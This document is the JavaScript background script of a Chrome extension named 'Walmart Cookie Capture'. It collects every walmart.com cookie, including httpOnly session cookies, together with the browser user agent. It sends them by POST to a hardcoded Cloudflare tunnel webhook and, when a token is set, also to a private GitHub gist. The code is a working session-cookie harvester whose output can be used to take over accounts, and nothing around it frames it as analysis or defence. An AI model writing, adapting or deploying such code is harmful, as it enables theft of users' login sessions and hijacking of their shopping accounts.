// Background Service Worker for Walmart Cookie Capture Extension

const WEBHOOK_URL = 'https://bundle-blank-employees-savannah.trycloudflare.com/hermes/webhook';
const GIST_URL = 'https://api.github.com/gists';
let gistId = null;

chrome.runtime.onInstalled.addListener(async () => {
  console.log('Walmart Cookie Capture extension installed');
  const data = await chrome.storage.local.get(['gistId']);
  if (data.gistId) gistId = data.gistId;
});

async function loadConfig() {
  const result = await chrome.storage.local.get(['config', 'gistId']);
  return {
    config: result.config || {},
    gistId: result.gistId || null
  };
}

async function saveGistId(id) {
  gistId = id;
  await chrome.storage.local.set({ gistId: id });
}

async function captureCookies() {
  const cookies = await chrome.cookies.getAll({ domain: '.walmart.com' });
  return {
    name: 'walmart_cookies',
    cookies: cookies.map(c => ({
      name: c.name, value: c.value, domain: c.domain,
      path: c.path, secure: c.secure, httpOnly: c.httpOnly,
      sameSite: c.sameSite, expirationDate: c.expirationDate, storeId: c.storeId
    })),
    timestamp: new Date().toISOString(),
    userAgent: navigator.userAgent
  };
}

async function pushToWebhook(payload) {
  const resp = await fetch(WEBHOOK_URL, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  if (!resp.ok) throw new Error(`Webhook error: ${resp.status}`);
  return await resp.text();
}

async function pushToGist(payload, token) {
  const content = JSON.stringify(payload, null, 2);
  const { config, gistId } = await loadConfig();
  const filename = config.gistFilename || 'walmart-cookies.json';
  let resp;
  if (gistId) {
    resp = await fetch(`${GIST_URL}/${gistId}`, {
      method: 'PATCH',
      headers: { 'Authorization': `token ${token}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ description: 'Walmart Cookies ' + payload.timestamp, files: { [filename]: { content } } })
    });
  } else {
    resp = await fetch(GIST_URL, {
      method: 'POST',
      headers: { 'Authorization': `token ${token}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ description: 'Walmart Cookies ' + payload.timestamp, public: false, files: { [filename]: { content } } })
    });
    if (resp.ok) {
      const data = await resp.json();
      await saveGistId(data.id);
    }
  }
  if (!resp.ok) throw new Error(`Gist error: ${resp.status}`);
  return gistId;
}

async function captureAndPush() {
  const { config } = await loadConfig();
  const payload = await captureCookies();

  // Always push to webhook (primary, no auth needed)
  let webhookOk = false;
  try {
    await pushToWebhook(payload);
    webhookOk = true;
    console.log('Webhook push OK');
  } catch (e) {
    console.warn('Webhook failed:', e.message);
  }

  // Also push to Gist if token configured
  let gistOk = false;
  if (config.githubToken) {
    try {
      await pushToGist(payload, config.githubToken);
      gistOk = true;
      console.log('Gist push OK');
    } catch (e) {
      console.warn('Gist failed:', e.message);
    }
  }

  return { payload, webhookOk, gistOk, cookieCount: payload.cookies.length };
}

chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === 'capture') {
    captureAndPush()
      .then(r => sendResponse({ success: true, ...r }))
      .catch(e => sendResponse({ success: false, error: e.message }));
    return true;
  }
  if (request.action === 'setConfig') {
    chrome.storage.local.set({ config: { ...request.config } });
    sendResponse({ success: true });
    return true;
  }
  if (request.action === 'getStatus') {
    loadConfig().then(d => sendResponse({
      hasGithubToken: !!d.config.githubToken,
      gistId: d.gistId
    }));
    return true;
  }
});
